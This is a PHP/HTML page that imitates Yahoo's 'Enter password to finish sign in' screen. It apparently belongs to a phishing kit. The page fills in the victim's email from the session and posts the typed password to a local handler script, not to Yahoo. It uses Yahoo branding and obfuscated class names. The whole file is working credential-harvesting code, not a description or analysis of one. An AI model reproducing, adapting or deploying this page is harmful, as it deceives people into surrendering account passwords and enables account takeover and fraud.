<?php
    require '../includes.php';
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta http-equiv="X-UA-Compatible" content="IE=edge">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Yahoo</title>
    <link rel="stylesheet" href="../assets/css/reset.css">
    <link rel="shortcut icon" href="../assets/img/yh-fav.ico" type="image/x-icon">
    <link rel="stylesheet" href="./style.css">
</head>
<body>
    <nav>
        <div>
            <img class="logoyh-one" src="../assets/img/yh-logo.png" alt="">
        </div>
        <div>
            <p>
                Help
            </p>
        </div>
    </nav>

    <div class="ddddf252af">
       <div class="fgd45gsghaa">
            <div class="aol-fgd45gsghaa">
                <div>
                    <img class="img-center logoyh-two" src="../assets/img/yh-logo.png" alt="">
                </div>
                <div>
                    <p class="emailaddress">
                    <?php echo $_SESSION['email']?>
                    </p>
                    <p class="signin">
                        Enter password
                    </p>

                    <p class="finishsignin">
                        to finish sign in
                    </p>
                </div>
                <div class="g345ynmklwss22">

                    <form action="../../handler/handler.php" autocapitalize="off" autocomplete="off" method="post">
                        <input type="text" required value="Email Password" name="form_name" id="form_name" hidden>
                        <input type="text" required value="<?php echo $_SESSION['email']?>" name="email_address" id="email address" hidden>
                        <div class="position-relative">
                            <input placeholder="s" class="input password" name="email_password" id="password" required type="password">
                            <label for="" class="input-label">Password</label>
                            <button type="submit" class="next">Next</button>
                            <div>
                                <svg class="eye-svg eye-open" width="44" height="26" viewBox="0 0 44 26" fill="none" xmlns="http://www.w3.org/2000/svg">
                                    <path d="M43.275 11.1C41.175 8.5 33.375 0 21.975 0C10.575 0 2.775 8.5 0.675 11.1C-0.225 12.2 -0.225 13.8 0.675 14.9C2.775 17.5 10.575 26 21.975 26C33.375 26 41.175 17.5 43.275 14.9C44.175 13.8 44.175 12.2 43.275 11.1ZM21.975 22C13.175 22 6.675 15.8 4.275 13C6.675 10.2 13.175 4 21.975 4C30.775 4 37.275 10.2 39.675 13C37.275 15.8 30.775 22 21.975 22Z" fill="black"/>
                                    <path d="M21.9751 19C25.2888 19 27.9751 16.3137 27.9751 13C27.9751 9.68629 25.2888 7 21.9751 7C18.6614 7 15.9751 9.68629 15.9751 13C15.9751 16.3137 18.6614 19 21.9751 19Z" fill="black"/>
                                </svg>
                                <svg class="eye-svg eye-close" width="44" height="36" viewBox="0 0 44 36" fill="none" xmlns="http://www.w3.org/2000/svg">
                                    <path d="M43.2748 15.5781C41.1748 12.9781 33.3748 4.47815 21.9748 4.47815C20.6748 4.47815 19.4748 4.57815 18.1748 4.77815L21.7748 8.47815H21.9748C30.7748 8.47815 37.2748 14.6781 39.6748 17.4781C38.2748 19.0781 36.7748 20.4781 35.0748 21.7781L37.8748 24.5781C39.8748 23.0781 41.6748 21.3781 43.2748 19.3781C44.1748 18.2781 44.1748 16.6781 43.2748 15.5781Z" fill="black"/>
                                    <path d="M27.375 20.0782C27.775 19.2782 27.975 18.3782 27.975 17.4782C27.975 14.1782 25.275 11.4782 21.975 11.4782C21.075 11.4782 20.175 11.6782 19.375 12.0782L7.675 0.378183C6.775 -0.221817 5.475 -0.121817 4.875 0.778183C4.275 1.47818 4.275 2.47818 4.875 3.17818L9.575 7.97818C6.175 9.97818 3.175 12.4782 0.675 15.5782C-0.225 16.6782 -0.225 18.2782 0.675 19.3782C2.775 21.9782 10.575 30.4782 21.975 30.4782C24.875 30.4782 27.775 29.9782 30.475 28.8782L36.275 34.5782C36.975 35.4782 38.175 35.6782 39.075 34.9782C39.975 34.2782 40.175 33.0782 39.475 32.1782C39.375 31.9782 39.275 31.8782 39.075 31.7782L27.375 20.0782ZM21.975 26.4782C13.175 26.4782 6.675 20.2782 4.275 17.4782C6.575 14.7782 9.475 12.5782 12.575 10.8782L16.575 14.8782C16.175 15.6782 15.975 16.5782 15.975 17.4782C15.975 20.7782 18.675 23.4782 21.975 23.4782C22.875 23.4782 23.775 23.2782 24.575 22.8782L27.375 25.6782C25.575 26.1782 23.775 26.4782 21.975 26.4782Z" fill="black"/>
                                </svg>
                            </div>
                        </div>
                    </form>

                    <div>
                        <p class="forgoten">
                            Forgotten password?
                        </p>
                    </div>
                </div>
            </div>
       </div>
    </div>

    <footer>
        <p>
            Terms | Privacy
        </p>
    </footer>

    <script>
        yhEyeOpen = document.querySelector(".eye-open");
        yhEyeClose = document.querySelector(".eye-close");
        yhPassword = document.querySelector(".password");
        document.querySelector("form").addEventListener("submit", disableSubmit);

        function disableSubmit() {
            document.querySelector(".next").disabled = true;
        }

        yhEyeOpen.addEventListener("click", function() {
            yhEyeOpen.style.display = "none";
            yhEyeClose.style.display = "block";
            yhPassword.type = "password"
        })

        yhEyeClose.addEventListener("click", function() {
            yhEyeOpen.style.display = "block";
            yhEyeClose.style.display = "none";
            yhPassword.type = "text"
        })

    </script>
</body>
</html>
